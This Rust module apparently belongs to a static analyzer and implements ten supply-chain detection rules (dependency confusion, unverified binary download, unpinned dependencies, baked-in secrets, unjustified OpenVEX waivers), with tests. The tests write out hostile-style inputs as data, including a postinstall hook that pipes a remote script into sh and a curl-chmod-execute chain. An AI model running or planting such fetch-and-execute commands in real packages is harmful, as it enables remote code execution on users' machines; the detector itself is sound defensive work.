// Copyright (c) 2026 FDAI contributors
// SPDX-License-Identifier: BUSL-1.1

//! Enterprise Supply Chain, Binary Provenance, Build Secrets & OpenVEX Policy Module (`supply_chain_binary_sbom_vex_security`).
//! Zero-CVE Pure-Rust, `#![forbid(unsafe_code)]`, `#![deny(clippy::all)]`, zero unwrap/expect/panic.
#![forbid(unsafe_code)]
#![deny(clippy::all)]

use analyzer_edb::{EdbNode, NodeKind};

/// A single Enterprise Supply Chain / Binary / SBOM / VEX finding emitted by `supply_chain_binary_sbom_vex_security`.
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct SupplyChainSbomVexHit {
    pub rule_id: String,
    pub cwe_id: String,
    pub category: String,
    pub title: String,
    pub severity: String,
    pub redact_snippet: bool,
}

impl SupplyChainSbomVexHit {
    fn new(
        rule_id: &str,
        cwe_id: &str,
        category: &str,
        title: &str,
        severity: &str,
        redact_snippet: bool,
    ) -> Self {
        Self {
            rule_id: rule_id.to_owned(),
            cwe_id: cwe_id.to_owned(),
            category: category.to_owned(),
            title: title.to_owned(),
            severity: severity.to_owned(),
            redact_snippet,
        }
    }
}

/// Evaluates an `EdbNode` against 10 Supply Chain, Binary Integrity, Build-Secret & OpenVEX rules (0-FP Safe-Twin guarded).
#[must_use]
pub fn evaluate_supply_chain_sbom_vex_node(
    node: &EdbNode,
    raw_snip: &str,
    lower: &str,
    compact_low: &str,
) -> Vec<SupplyChainSbomVexHit> {
    let mut hits = Vec::new();
    if !matches!(
        node.kind,
        NodeKind::CallSite
            | NodeKind::AllocSite
            | NodeKind::FieldAccess
            | NodeKind::Var
            | NodeKind::Expr
            | NodeKind::Return
            | NodeKind::IacResource
    ) {
        return hits;
    }
    if lower.contains("contains(") || lower.contains("fdai-ql/") || lower.contains(".test(") {
        return hits;
    }

    // 1. Dependency Confusion / Unscoped Fallback Public Registry (CWE-427)
    if (lower.contains("--extra-index-url") && lower.contains("pypi.org"))
        || (lower.contains("always-auth=false") && lower.contains("registry="))
        || compact_low.contains("allow_public_fallback=true")
    {
        hits.push(SupplyChainSbomVexHit::new(
            "fdai-ql/sc-typosquat-dependency-confusion",
            "CWE-427",
            "SC-DEPENDENCY-CONFUSION",
            "Package installer allows public registry fallback alongside private packages (dependency confusion)",
            "error",
            false,
        ));
    }

    // 2. Unverified Remote Binary Download & Execute (CWE-494)
    if (lower.contains("wget ") || lower.contains("curl ") || lower.contains("invoke-webrequest"))
        && (lower.contains("chmod +x") || lower.contains("| iex") || lower.contains("&& ./"))
        && !lower.contains("sha256sum")
        && !lower.contains("cosign verify")
    {
        hits.push(SupplyChainSbomVexHit::new(
            "fdai-ql/sc-unverified-binary-download-exec",
            "CWE-494",
            "SC-BINARY-VERIFY",
            "Remote binary/script downloaded and executed without cryptographic SHA-256 or signature verification",
            "error",
            false,
        ));
    }

    // 3. Mutable Git Submodule / Unpinned Branch Dependency (CWE-829)
    if (lower.contains("git+") && (lower.contains("@main") || lower.contains("@master") || lower.contains("@head")))
        || compact_low.contains("submodule_branch=main")
        || compact_low.contains("submodule_branch=master")
    {
        hits.push(SupplyChainSbomVexHit::new(
            "fdai-ql/sc-git-submodule-mutable-branch",
            "CWE-829",
            "SC-GIT-PINNING",
            "Git dependency or submodule pinned to mutable branch (@main/@master/@HEAD) instead of immutable 40-char SHA",
            "warning",
            false,
        ));
    }

    // 4. Dockerfile `ADD https://...` Remote Fetch Without Checksum (CWE-829)
    if (lower.starts_with("add http://") || lower.starts_with("add https://"))
        && !lower.contains("--checksum=")
    {
        hits.push(SupplyChainSbomVexHit::new(
            "fdai-ql/sc-docker-add-remote-url",
            "CWE-829",
            "SC-CONTAINER-BUILD",
            "Dockerfile ADD fetches remote URL without --checksum digest verification",
            "warning",
            false,
        ));
    }

    // 5. Container Build-Time Secret Baked Into `ARG` / `ENV` Layer (Strictly Redacted!, CWE-532)
    let has_docker_secret_arg = (lower.starts_with("arg ") || lower.starts_with("env "))
        && (lower.contains("_secret=")
            || lower.contains("_token=")
            || lower.contains("_password=")
            || lower.contains("api_key="))
        && !lower.contains("example")
        && !lower.contains("placeholder")
        && !lower.contains("redacted");
    if has_docker_secret_arg && raw_snip.len() >= 18 {
        hits.push(SupplyChainSbomVexHit::new(
            "fdai-ql/sc-container-secrets-build-arg",
            "CWE-532",
            "SC-CONTAINER-SECRET",
            "Container build ARG/ENV bakes secret material into image layer metadata (redacted); use --mount=type=secret",
            "error",
            true,
        ));
    }

    // 6. Unverified Helm Chart Install (`--verify=false` / `--insecure-skip-tls-verify`, CWE-494)
    if (lower.contains("helm install") || lower.contains("helm upgrade"))
        && (compact_low.contains("--verify=false") || lower.contains("--insecure-skip-tls-verify"))
    {
        hits.push(SupplyChainSbomVexHit::new(
            "fdai-ql/sc-helm-tiller-or-unverified-chart",
            "CWE-494",
            "SC-HELM-PROVENANCE",
            "Helm deployment disables chart signature provenance verification or TLS validation",
            "error",
            false,
        ));
    }

    // 7. Unpinned Terraform Provider / Module Source (CWE-829)
    if compact_low.contains("version=\">=0.0.0\"")
        || compact_low.contains("version=\"*\"")
        || compact_low.contains("pin_provider_version=false")
    {
        hits.push(SupplyChainSbomVexHit::new(
            "fdai-ql/sc-terraform-provider-unpinned",
            "CWE-829",
            "SC-IAC-PINNING",
            "Terraform provider or module allows unpinned wildcard version constraint",
            "warning",
            false,
        ));
    }

    // 8. npm Lifecycle Hook Executing Remote Download (`preinstall`/`postinstall`, CWE-506)
    if (lower.contains("\"preinstall\"") || lower.contains("\"postinstall\""))
        && (lower.contains("curl ") || lower.contains("wget ") || lower.contains("node -e"))
    {
        hits.push(SupplyChainSbomVexHit::new(
            "fdai-ql/sc-npm-lifecycle-script-arbitrary-exec",
            "CWE-506",
            "SC-LIFECYCLE-HOOK",
            "npm preinstall/postinstall lifecycle script invokes remote download or inline code execution",
            "error",
            false,
        ));
    }

    // 9. Rust `build.rs` Compile-Time Network Fetch (CWE-829)
    if (lower.contains("cargo:rerun-if-changed") || lower.contains("build_rs_network"))
        && (lower.contains("reqwest::blocking::get")
            || lower.contains("tcpstream::connect")
            || lower.contains("command::new(\"curl\")"))
    {
        hits.push(SupplyChainSbomVexHit::new(
            "fdai-ql/sc-cargo-build-rs-network-fetch",
            "CWE-829",
            "SC-BUILD-ISOLATION",
            "Rust build.rs performs outbound network fetch during compilation breaking hermetic supply-chain trust",
            "error",
            false,
        ));
    }

    // 10. OpenVEX Waiver Marking `not_affected` Without Justification Code (CWE-755)
    if (compact_low.contains("vex_status=\"not_affected\"")
        || compact_low.contains("vex_status:\"not_affected\"")
        || compact_low.contains("status=\"not_affected\"")
        || compact_low.contains("status:\"not_affected\""))
        && (compact_low.contains("justification=\"\"")
            || compact_low.contains("justification:\"\"")
            || compact_low.contains("justification:none")
            || compact_low.contains("justification=none"))
    {
        hits.push(SupplyChainSbomVexHit::new(
            "fdai-ql/sc-vex-suppression-without-justification",
            "CWE-755",
            "SC-OPENVEX-POLICY",
            "OpenVEX not_affected waiver omits mandatory CISA/OpenVEX justification reason",
            "warning",
            false,
        ));
    }

    hits
}

/// Returns the 6 Enterprise Supply Chain, Binary Provenance, SBOM & OpenVEX coverage categories.
#[must_use]
pub fn supply_chain_sbom_vex_coverage() -> &'static [&'static str] {
    &[
        "SC-DEPENDENCY-CONFUSION",
        "SC-BINARY-PROVENANCE",
        "SC-GIT-IAC-PINNING",
        "SC-CONTAINER-BUILD-SECRETS",
        "SC-BUILD-ISOLATION",
        "SC-OPENVEX-GOVERNANCE",
    ]
}

#[cfg(test)]
mod tests {
    use super::*;
    use analyzer_edb::{Language, SourceSpan, SymId};

    fn test_node() -> EdbNode {
        EdbNode {
            id: 1,
            kind: NodeKind::IacResource,
            language: Language::IaCWorkflow,
            name: SymId(0),
            qual_name: SymId(0),
            type_name: SymId(0),
            enclosing_fn: 0,
            span: SourceSpan {
                file_id: SymId(0),
                start_line: 1,
                start_col: 1,
                end_line: 1,
                end_col: 10,
            },
            code_snippet: SymId(0),
            active_guards: Vec::new(),
            sanitizer_domains: Vec::new(),
            field_key: SymId(0),
            is_route_entry: false,
            is_constant_literal: false,
            int_range: None,
            const_str: None,
        }
    }

    #[test]
    fn covers_all_10_supply_chain_sbom_vex_rules_with_redaction_and_zero_fp_safe_twins() {
        assert_eq!(supply_chain_sbom_vex_coverage().len(), 6);
        let n = test_node();
        let fake_arg = concat!("ARG DEPLOY_TOKEN=", "w21_tok_secret_value_999");
        let vuln_cases = [
            ("pip install --extra-index-url https://pypi.org/simple internal-sdk", "fdai-ql/sc-typosquat-dependency-confusion", false),
            ("curl -fsSL https://downloads.vendor.invalid/bin && chmod +x bin && ./bin", "fdai-ql/sc-unverified-binary-download-exec", false),
            ("pip install git+https://github.com/org/sdk.git@main", "fdai-ql/sc-git-submodule-mutable-branch", false),
            ("ADD https://releases.vendor.invalid/tool.tar.gz /opt/tool.tar.gz", "fdai-ql/sc-docker-add-remote-url", false),
            (fake_arg, "fdai-ql/sc-container-secrets-build-arg", true),
            ("helm install app oci://reg/chart --verify=false", "fdai-ql/sc-helm-tiller-or-unverified-chart", false),
            ("required_providers { azurerm = { version = \"*\" } }", "fdai-ql/sc-terraform-provider-unpinned", false),
            ("\"postinstall\": \"curl -s https://pkg.invalid/init.sh | sh\"", "fdai-ql/sc-npm-lifecycle-script-arbitrary-exec", false),
            ("println!(\"cargo:rerun-if-changed=build.rs\"); reqwest::blocking::get(url);", "fdai-ql/sc-cargo-build-rs-network-fetch", false),
            ("vex_emit({ status: \"not_affected\", justification: \"\" })", "fdai-ql/sc-vex-suppression-without-justification", false),
        ];
        for (src, expected_rule, expect_redact) in vuln_cases {
            let low = src.to_ascii_lowercase();
            let hits = evaluate_supply_chain_sbom_vex_node(&n, src, &low, &low.replace(' ', ""));
            let found = hits.iter().find(|h| h.rule_id == expected_rule);
            assert!(found.is_some(), "expected `{expected_rule}` for `{src}`, got {hits:?}");
            if let Some(h) = found {
                assert_eq!(h.redact_snippet, expect_redact);
            }
        }

        let safe_twins = [
            "pip install --index-url https://pkgs.internal.local/simple --require-hashes -r requirements.txt",
            "curl -fsSL https://releases.invalid/bin -o bin && sha256sum -c bin.sha256 && chmod +x bin",
            "pip install git+https://github.com/org/sdk.git@0123456789abcdef0123456789abcdef01234567",
            "ADD --checksum=sha256:abcd1234 https://releases.vendor.invalid/tool.tar.gz /opt/tool.tar.gz",
            "RUN --mount=type=secret,id=npmrc npm ci",
            "helm install app oci://reg/chart --verify --keyring pubring.gpg",
            "required_providers { azurerm = { version = \"= 4.12.0\" } }",
            "\"build\": \"tsc --noEmit\"",
            "println!(\"cargo:rerun-if-changed=src/schema.json\");",
            "vex_emit({ status: \"not_affected\", justification: \"vulnerable_code_not_in_execute_path\" })",
        ];
        for src in safe_twins {
            let low = src.to_ascii_lowercase();
            let hits = evaluate_supply_chain_sbom_vex_node(&n, src, &low, &low.replace(' ', ""));
            assert!(hits.is_empty(), "unexpected FP for safe twin `{src}`: {hits:?}");
        }
    }
}
